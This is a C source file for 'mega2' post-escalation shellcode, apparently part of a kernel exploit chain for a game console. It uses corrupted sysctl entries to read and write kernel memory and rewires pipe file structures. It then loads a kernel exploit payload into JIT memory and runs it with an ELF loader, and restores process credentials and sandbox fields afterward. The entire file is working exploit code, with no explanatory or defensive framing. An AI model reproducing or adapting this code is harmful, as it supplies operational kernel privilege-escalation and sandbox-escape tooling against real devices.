/*
 * Mega post-esc shellcode v2: cleanup + kexp load + launch, all native.
 * FLAT style: all args via byte offsets, no nested structs, no globals.
 *
 * Key difference from v1: NO TCP recvfrom. kexp and elfldr are pre-loaded
 * into staging memory by ROP chains before this shellcode is called.
 * The shellcode uses memcpy to copy them to their final locations.
 *
 * Args layout: see post_esc.c for +0x00..+0xC8, then:
 *   +0xD0: fn_jitshm_create
 *   +0xD8: fn_mmap
 *   +0xE0: fn_pthread_create
 *   +0xE8: fn_pthread_join
 *   +0xF0: fn_memcpy
 *   +0xF8: allproc_addr
 *   +0x100: kexp_staging
 *   +0x108: kexp_size (u32), elfldr_size (u32)
 *   +0x110: elfldr_staging
 *   +0x118: data[] — cleanup_ids[num_ids], cleanup_fds[num_fds], then output
 *
 * Output (after data[]):
 *   +0x00..+0x28: same as cleanup.c
 *   +0x2C: kexp_rv (int32)
 *   +0x30: status (int32)
 */
#include <stdint.h>
#include <stddef.h>

typedef int (*sysctl_fn_t)(const int *, unsigned int, void *, size_t *,
                            const void *, size_t);
typedef int (*pipe2_fn_t)(int *, int);
typedef int (*close_fn_t)(int);
typedef int (*aio_fn_t)(uint32_t *, int, uint32_t *);
typedef int (*jitshm_fn_t)(const char *, uint64_t, int);
typedef void *(*mmap_fn_t)(void *, uint64_t, int, int, int, int64_t);
typedef int (*pcreate_fn_t)(void *, void *, void *, void *, const char *);
typedef int (*pjoin_fn_t)(void *, void **);
typedef void *(*memcpy_fn_t)(void *, const void *, uint64_t);

#define FDS 0x30
#define PAGE_SIZE 0x4000

static void sethi(sysctl_fn_t fn, const int *mo, unsigned ol,
                  uint32_t h, uint32_t *chi) {
    if (h == *chi) return;
    uint32_t v = h;
    fn(mo, ol, 0, 0, &v, 4);
    *chi = h;
}

static uint32_t kr32(sysctl_fn_t fn, const int *mw, unsigned wl,
                     const int *mr, unsigned rl, uint32_t lo) {
    uint32_t v = lo;
    fn(mw, wl, 0, 0, &v, 4);
    uint32_t out;
    size_t len = 4;
    fn(mr, rl, &out, &len, 0, 0);
    return out;
}

static uint64_t kr64(sysctl_fn_t fn, const int *mw, unsigned wl,
                     const int *mr, unsigned rl, const int *mo, unsigned ol,
                     uint64_t addr, uint32_t *chi) {
    sethi(fn, mo, ol, (uint32_t)(addr >> 32), chi);
    uint32_t lo = kr32(fn, mw, wl, mr, rl, (uint32_t)addr);
    uint32_t hi = kr32(fn, mw, wl, mr, rl, (uint32_t)(addr + 4));
    return (uint64_t)lo | ((uint64_t)hi << 32);
}

static void kw32(sysctl_fn_t fn, const int *mw, unsigned wl,
                 const int *mr, unsigned rl, const int *mo, unsigned ol,
                 uint64_t addr, uint32_t value, uint32_t *chi) {
    sethi(fn, mo, ol, (uint32_t)(addr >> 32), chi);
    uint32_t lo = (uint32_t)addr;
    fn(mw, wl, 0, 0, &lo, 4);
    fn(mr, rl, 0, 0, &value, 4);
}

int mega2(void *args) {
    uint8_t *a = (uint8_t *)args;

    sysctl_fn_t fn = *(sysctl_fn_t *)(a + 0x00);
    pipe2_fn_t p2 = *(pipe2_fn_t *)(a + 0x08);
    close_fn_t cl = *(close_fn_t *)(a + 0x10);
    aio_fn_t ac = *(aio_fn_t *)(a + 0x18);
    int *mw = (int *)(a + 0x20);
    int *mr = (int *)(a + 0x30);
    int *mo = (int *)(a + 0x40);
    unsigned wl = *(uint32_t *)(a + 0x50);
    unsigned rl = *(uint32_t *)(a + 0x54);
    unsigned ol = *(uint32_t *)(a + 0x58);
    uint64_t fdp = *(uint64_t *)(a + 0x60);
    uint64_t fproc = *(uint64_t *)(a + 0x68);
    uint32_t aio_off = *(uint32_t *)(a + 0x70);
    uint32_t w_off = *(uint32_t *)(a + 0x74);
    uint32_t okind = *(uint32_t *)(a + 0x78);
    uint32_t stop_after = *(uint32_t *)(a + 0x7C);
    uint32_t nids = *(uint32_t *)(a + 0xC8);
    uint32_t nfds = *(uint32_t *)(a + 0xCC);

    jitshm_fn_t jitshm = *(jitshm_fn_t *)(a + 0xD0);
    mmap_fn_t mmapfn = *(mmap_fn_t *)(a + 0xD8);
    pcreate_fn_t pcreate = *(pcreate_fn_t *)(a + 0xE0);
    pjoin_fn_t pjoin = *(pjoin_fn_t *)(a + 0xE8);
    memcpy_fn_t mcpy = *(memcpy_fn_t *)(a + 0xF0);
    uint64_t allproc_addr = *(uint64_t *)(a + 0xF8);
    void *kexp_staging = (void *)*(uint64_t *)(a + 0x100);
    uint32_t kexp_size = *(uint32_t *)(a + 0x108);
    uint32_t elfldr_size = *(uint32_t *)(a + 0x10C);
    void *elfldr_staging = (void *)*(uint64_t *)(a + 0x110);

    uint64_t ucred_addr = *(uint64_t *)(a + 0x118);
    uint32_t *orig_ucred = (uint32_t *)(a + 0x120);

    uint32_t *ids = (uint32_t *)(a + 0x160);
    uint32_t *fds_arr = ids + nids;
    uint8_t *out = (uint8_t *)(fds_arr + nfds);

    uint32_t chi = 0xFFFFFFFF;
    *(int32_t *)(out + 0x30) = -1;

    /* ── Pipes ── */
    int mp[2], vp[2];
    if (p2(mp, 0) != 0) return -1;
    if (p2(vp, 0) != 0) return -2;
    *(int32_t *)(out + 0x00) = mp[0];
    *(int32_t *)(out + 0x04) = mp[1];
    *(int32_t *)(out + 0x08) = vp[0];
    *(int32_t *)(out + 0x0C) = vp[1];
    if (stop_after == 1) { *(int32_t *)(out + 0x30) = 1; return 0; }

    /* ── Crossing ── */
    uint64_t fdt = kr64(fn, mw, wl, mr, rl, mo, ol, fdp, &chi);
    uint64_t ofiles = fdt + 8;
    uint64_t mfp = kr64(fn, mw, wl, mr, rl, mo, ol, ofiles + mp[0] * FDS, &chi);
    uint64_t mfd = kr64(fn, mw, wl, mr, rl, mo, ol, mfp, &chi);
    uint64_t vfp = kr64(fn, mw, wl, mr, rl, mo, ol, ofiles + vp[0] * FDS, &chi);
    uint64_t vfd = kr64(fn, mw, wl, mr, rl, mo, ol, vfp, &chi);
    *(uint64_t *)(out + 0x10) = mfd;
    *(uint64_t *)(out + 0x18) = vfd;
    kw32(fn, mw, wl, mr, rl, mo, ol, mfd + 0x10, (uint32_t)vfd, &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, mfd + 0x14, (uint32_t)(vfd >> 32), &chi);
    if (stop_after == 2) { *(int32_t *)(out + 0x30) = 2; return 0; }

    /* ── fhold ── */
    int pf[4] = { mp[0], mp[1], vp[0], vp[1] };
    for (int i = 0; i < 4; i++) {
        uint64_t fp = kr64(fn, mw, wl, mr, rl, mo, ol, ofiles + pf[i] * FDS, &chi);
        sethi(fn, mo, ol, (uint32_t)((fp + 0x28) >> 32), &chi);
        uint32_t cnt = kr32(fn, mw, wl, mr, rl, (uint32_t)(fp + 0x28));
        kw32(fn, mw, wl, mr, rl, mo, ol, fp + 0x28, cnt + 1, &chi);
    }
    if (stop_after == 3) { *(int32_t *)(out + 0x30) = 3; return 0; }

    /* ── Waiter cleanup ── */
    uint64_t at = kr64(fn, mw, wl, mr, rl, mo, ol, fproc + aio_off, &chi);
    int zeroed = 0;
    for (uint32_t i = 0; i < nids; i++) {
        uint32_t aid = ids[i];
        uint64_t bk = kr64(fn, mw, wl, mr, rl, mo, ol,
                           at + (aid % 0x2000) / 0x80 * 8, &chi);
        if (!bk) continue;
        uint64_t en = kr64(fn, mw, wl, mr, rl, mo, ol,
                           bk + (aid % 0x80) * 0x30 + 0x10, &chi);
        if (!en) continue;
        uint64_t ba = kr64(fn, mw, wl, mr, rl, mo, ol, en + 0x10, &chi);
        if (!ba) continue;
        uint64_t w = kr64(fn, mw, wl, mr, rl, mo, ol, ba + w_off, &chi);
        if (w) {
            kw32(fn, mw, wl, mr, rl, mo, ol, ba + w_off, 0, &chi);
            kw32(fn, mw, wl, mr, rl, mo, ol, ba + w_off + 4, 0, &chi);
            zeroed++;
        }
    }
    *(int32_t *)(out + 0x20) = zeroed;
    if (stop_after == 4) { *(int32_t *)(out + 0x30) = 4; return 0; }

    /* ── AIO cancel + close fds ── */
    *(int32_t *)(out + 0x24) = ac(ids, nids, ids);
    int closed = 0;
    for (uint32_t i = 0; i < nfds; i++) { cl(fds_arr[i]); closed++; }
    *(int32_t *)(out + 0x28) = closed;

    /* ── Load kexp.bin: JIT shm + mmap + memcpy from staging ── */
    uint32_t kexp_pages = (kexp_size + PAGE_SIZE - 1) & ~(PAGE_SIZE - 1);
    char empty = 0;
    int jit_fd = jitshm(&empty, kexp_pages, 7);
    if (jit_fd < 0) { *(int32_t *)(out + 0x30) = -10; return -10; }

    void *kexp_base = mmapfn(0, kexp_pages, 7, 1, jit_fd, 0);
    if (kexp_base == (void *)(int64_t)-1) { *(int32_t *)(out + 0x30) = -11; return -11; }

    mcpy(kexp_base, kexp_staging, kexp_size);

    /* ── Load elfldr.elf: anon mmap + memcpy from staging ── */
    uint32_t elf_pages = (elfldr_size + PAGE_SIZE - 1) & ~(PAGE_SIZE - 1);
    void *elf_base = mmapfn(0, elf_pages, 3, 0x1002, -1, 0);
    if (elf_base == (void *)(int64_t)-1) { *(int32_t *)(out + 0x30) = -12; return -12; }

    mcpy(elf_base, elfldr_staging, elfldr_size);

    /* ── Spawn kexp thread ── */
    uint64_t kargs[5];
    uint32_t *kfds = (uint32_t *)kargs;
    kfds[0] = mp[0]; kfds[1] = mp[1];
    kfds[2] = vp[0]; kfds[3] = vp[1];
    kargs[2] = allproc_addr;
    kargs[3] = (uint64_t)elf_base;
    kargs[4] = elfldr_size;

    void *thread = 0;
    int crv = pcreate(&thread, 0, kexp_base, kargs, 0);
    if (crv != 0) { *(int32_t *)(out + 0x30) = -13; return -13; }

    void *kret = 0;
    pjoin(thread, &kret);
    *(int32_t *)(out + 0x2C) = (int32_t)(int64_t)kret;

    /* ── Restore original ucred (sysctl R/W still active) ──
     * kexp is done, elfldr runs in SceRedisServer. SceShellCore no longer
     * needs root/prison0. Restore original security context to prevent
     * libssl2/PFAuthClient failures from changed ucred. */
    #define OFF_UID    0x04
    #define OFF_RUID   0x08
    #define OFF_SVUID  0x0C
    #define OFF_NGRP   0x10
    #define OFF_RGID   0x14
    #define OFF_SVGID  0x18
    #define OFF_CAPS0  0x68
    #define OFF_CAPS1  0x60
    #define OFF_PRISON 0x30

    kw32(fn, mw, wl, mr, rl, mo, ol, ucred_addr + OFF_UID, orig_ucred[0], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ucred_addr + OFF_RUID, orig_ucred[1], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ucred_addr + OFF_SVUID, orig_ucred[2], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ucred_addr + OFF_NGRP, orig_ucred[3], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ucred_addr + OFF_RGID, orig_ucred[4], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ucred_addr + OFF_SVGID, orig_ucred[5], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ucred_addr + OFF_CAPS0, orig_ucred[6], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ucred_addr + OFF_CAPS0 + 4, orig_ucred[7], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ucred_addr + OFF_CAPS1, orig_ucred[8], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ucred_addr + OFF_CAPS1 + 4, orig_ucred[9], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ucred_addr + OFF_PRISON, orig_ucred[10], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ucred_addr + OFF_PRISON + 4, orig_ucred[11], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ucred_addr + 0x80, orig_ucred[12], &chi);

    /* ── Close DHCPv6 sockets + zero state (enables reinit) ── */
    uint64_t N_base2 = (uint64_t)mcpy - 0x31690;
    int32_t *dhcp6_fd  = (int32_t *)(N_base2 + 0x65248);
    int32_t *ra_fd     = (int32_t *)(N_base2 + 0x6524C);
    int32_t *epoll_fd  = (int32_t *)(N_base2 + 0x65250);
    if (*dhcp6_fd > 2) cl(*dhcp6_fd);
    if (*ra_fd > 2) cl(*ra_fd);
    if (*epoll_fd > 2) cl(*epoll_fd);
    /* Zero all DHCPv6 globals so sceNetAddrConfig6Start can reinitialize */
    for (int g = 0; g < 11; g++)
        *(uint64_t *)(N_base2 + 0x65218 + g * 8) = 0;

    /* ── OID restore (kills sysctl R/W) ── */
    uint64_t ck = *(uint64_t *)(a + 0x80);
    uint64_t ca = *(uint64_t *)(a + 0x88);
    uint32_t *sc = (uint32_t *)(a + 0x90);
    uint64_t bk2 = *(uint64_t *)(a + 0x98);
    uint64_t ba2 = *(uint64_t *)(a + 0xA0);
    uint32_t *sb = (uint32_t *)(a + 0xA8);
    uint64_t ak = *(uint64_t *)(a + 0xB0);
    uint64_t aa = *(uint64_t *)(a + 0xB8);
    uint32_t *sa = (uint32_t *)(a + 0xC0);

    sethi(fn, mo, ol, (uint32_t)(ck >> 32), &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ck, okind, &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ca, sc[0], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ca + 4, sc[1], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ck - 0x1C + 0x58, 0, &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ck - 0x1C + 0x5C, 0, &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, bk2, okind, &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ba2, sb[0], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ba2 + 4, sb[1], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, bk2 - 0x1C + 0x58, 0, &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, bk2 - 0x1C + 0x5C, 0, &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ak, okind, &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, aa, sa[0], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, aa + 4, sa[1], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ak - 0x1C + 0x5C, 0, &chi);

    *(int32_t *)(out + 0x30) = 0;
    return 0;
}
